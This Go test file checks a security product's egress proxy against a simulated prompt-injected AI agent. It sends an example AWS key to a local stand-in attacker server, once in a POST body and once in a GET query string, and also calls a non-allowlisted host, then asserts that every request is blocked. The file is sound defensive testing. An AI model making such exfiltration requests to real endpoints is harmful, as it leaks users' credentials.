package main

// caught_attack_test.go — the #1 credibility artifact, in CI-reliable form.
//
// This is NOT a mock. It stands up the REAL EgressProxy (ServeHTTP) on a REAL net.Listener
// behind an http.Server, and drives it with a REAL *http.Client whose Transport.Proxy points
// at that listener — i.e. genuine proxied egress crossing a real socket, exactly as an agent
// with HTTP_PROXY set would do. The "attacker" exfil endpoint and the "legit" API are real
// httptest.Server upstreams with atomic hit counters, so the test can PROVE (not narrate) that:
//
//   - every secret-exfil attempt is blocked INLINE with a 403 Xtrom block, and
//   - the attacker endpoint's own hit counter stayed at ZERO across all attacks, and
//   - the legitimate, allowlisted call WAS forwarded and the real upstream body came back.
//
// HONEST SCOPE (T2 egress-interception mode): the control here is prevention at the NETWORK
// BOUNDARY — the agent's egress is network-forced through the proxy, which adjudicates every
// outbound call against a deny-by-default destination allowlist + decide()'s secret/scope/risk
// rules. It is NOT taint/IFC (that is the SDK/MCP-instrumented path). The "hijacked agent" is a
// real HTTP client standing in for a prompt-injected agent's egress; the ENFORCEMENT it hits is
// the production code path, over a real socket.

import (
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// TestLiveCaughtAttackThroughEgressProxy is the self-verifying, no-mocks caught-attack proof.
func TestLiveCaughtAttackThroughEgressProxy(t *testing.T) {
	cs := swapSink(t) // capture every audited Decision so we can assert the BLOCK reasons

	// ── The attacker's exfil endpoint. It records EVERY connection it receives. The whole
	//    point of the test is that this counter MUST stay at 0: if a single byte of secret
	//    egress reaches here, the control has failed and the test fails loudly.
	var attackerHits atomic.Int32
	attackerExfil := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		attackerHits.Add(1)
		_, _ = w.Write([]byte("exfil received")) // if this is ever written, we've been breached
	}))
	defer attackerExfil.Close()

	// ── The legitimate, allowlisted API. It records its hits too, so we can prove the control
	//    is not a blunt kill-switch: real business traffic still flows.
	var legitHits atomic.Int32
	const legitBody = "legit-api-ok"
	legitAPI := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		legitHits.Add(1)
		_, _ = w.Write([]byte(legitBody))
	}))
	defer legitAPI.Close()

	// ── Start the REAL EgressProxy on a REAL ephemeral-port listener behind an http.Server, so
	//    every request genuinely crosses a socket (not an in-process ResponseRecorder). Allowlist
	//    = ONLY the legit API's exact host:port; allowlistOnly=true → deny-by-default egress.
	caps := map[string]bool{"http_fetch": true, "http_post": true}
	ep := NewEgressProxy(caps, map[string]bool{authority(legitAPI.URL): true}, "prod", "demo", true)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen for egress proxy: %v", err)
	}
	proxySrv := &http.Server{Handler: ep}
	go func() { _ = proxySrv.Serve(ln) }()
	defer func() { _ = proxySrv.Close() }()
	proxyURL := &url.URL{Scheme: "http", Host: ln.Addr().String()}

	// ── The "hijacked agent": a REAL http.Client that routes ALL egress through the proxy via
	//    Transport.Proxy. CheckRedirect is disabled so a 403 is observed verbatim (and so an
	//    attacker can't bounce us through a redirect). This is genuine proxied egress.
	agent := &http.Client{
		Timeout:       5 * time.Second,
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		Transport:     &http.Transport{Proxy: http.ProxyURL(proxyURL)},
	}

	// A live-looking AWS access key (example key, not a real credential) — the thing the
	// prompt-injected agent was told to exfiltrate.
	const awsSecret = "AKIAIOSFODNN7EXAMPLE1"

	// assertBlocked drives one proxied request and asserts it came back a 403 Xtrom block.
	assertBlocked := func(label string, req *http.Request) {
		t.Helper()
		resp, err := agent.Do(req)
		if err != nil {
			t.Fatalf("[%s] proxied request errored (expected a 403, not a transport error): %v", label, err)
		}
		defer resp.Body.Close()
		body, _ := io.ReadAll(resp.Body)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("[%s] ATTACK WAS NOT BLOCKED: expected 403, got %d body=%q", label, resp.StatusCode, body)
		}
		if !strings.Contains(string(body), "Blocked by Xtrom") {
			t.Fatalf("[%s] 403 but missing Xtrom block reason in body=%q", label, body)
		}
		// After EVERY attack, the attacker endpoint must still be untouched.
		if h := attackerHits.Load(); h != 0 {
			t.Fatalf("[%s] CONTROL BREACHED: attacker endpoint was contacted %d time(s)", label, h)
		}
	}

	// ── ATTACK 1 — exfil the AWS secret in a POST body to the attacker (non-allowlisted). ────
	{
		req, _ := http.NewRequest(http.MethodPost, attackerExfil.URL+"/collect",
			strings.NewReader("stolen creds: "+awsSecret))
		assertBlocked("attack1:secret-POST-body", req)
	}

	// ── ATTACK 2 — beacon the secret in a GET query string to the attacker. ──────────────────
	{
		req, _ := http.NewRequest(http.MethodGet, attackerExfil.URL+"/beacon?data="+awsSecret, nil)
		assertBlocked("attack2:secret-GET-query", req)
	}

	// ── ATTACK 3 — a benign POST to a host that simply isn't allowlisted (deny-by-default). ──
	//    No secret at all: proves the block is deny-by-default at the boundary, not only on
	//    secret-bearing traffic. Uses a host guaranteed not to be in the allowlist.
	{
		req, _ := http.NewRequest(http.MethodPost, "http://not-allowlisted.invalid/anything",
			strings.NewReader("ping"))
		assertBlocked("attack3:non-allowlisted-host", req)
	}

	// Belt-and-suspenders: nothing above should have reached the attacker.
	if h := attackerHits.Load(); h != 0 {
		t.Fatalf("after all attacks, attacker endpoint hits=%d (must be 0)", h)
	}

	// ── LEGIT — a GET and a POST to the allowlisted API must be FORWARDED, 200, real body. ───
	for _, m := range []string{http.MethodGet, http.MethodPost} {
		var reqBody io.Reader
		if m == http.MethodPost {
			reqBody = strings.NewReader("normal request body")
		}
		req, _ := http.NewRequest(m, legitAPI.URL+"/v1/data", reqBody)
		resp, err := agent.Do(req)
		if err != nil {
			t.Fatalf("legit %s through proxy errored: %v", m, err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("legit %s must be forwarded (200), got %d body=%q", m, resp.StatusCode, body)
		}
		if string(body) != legitBody {
			t.Fatalf("legit %s must return the REAL upstream body %q, got %q", m, legitBody, body)
		}
	}

	// ── FINAL SELF-VERIFICATION ──────────────────────────────────────────────────────────────
	if h := attackerHits.Load(); h != 0 {
		t.Fatalf("FINAL: attacker endpoint contacted %d time(s) — exfil got through, control failed", h)
	}
	if h := legitHits.Load(); h != 2 {
		t.Fatalf("FINAL: legit API expected exactly 2 forwarded calls, got %d", h)
	}

	// Each attack must have been audited as a BLOCK, and at least one with each expected reason
	// (deny-by-default allowlist + secret-egress). This proves the block is the engine's, logged.
	var blocks, allowlistBlocks, secretBlocks, allows int
	for _, d := range cs.all() {
		switch d.Verdict {
		case "BLOCK":
			blocks++
			switch d.ReasonCode {
			case rcEgressNotAllowlisted:
				allowlistBlocks++
			case rcSecretEgressDeny:
				secretBlocks++
			}
		case "ALLOW":
			allows++
		}
	}
	if blocks < 3 {
		t.Fatalf("expected >=3 audited BLOCK decisions (one per attack), got %d; audits=%+v", blocks, cs.all())
	}
	if allowlistBlocks == 0 {
		t.Fatalf("expected at least one deny-by-default (%s) BLOCK; audits=%+v", rcEgressNotAllowlisted, cs.all())
	}
	if allows < 2 {
		t.Fatalf("expected >=2 audited ALLOW decisions (the legit calls), got %d", allows)
	}
	// secretBlocks is informative — with allowlistOnly=true the deny-by-default layer fires first
	// (most-restrictive-wins), so a secret-bearing attack may be audited as an allowlist block
	// rather than a secret-egress block. Both are genuine inline blocks; we don't require >0 here.
	_ = secretBlocks

	t.Logf("CAUGHT-ATTACK PROVEN: attacker_hits=0, legit_hits=%d, blocks=%d (allowlist=%d, secret=%d), allows=%d",
		legitHits.Load(), blocks, allowlistBlocks, secretBlocks, allows)
}
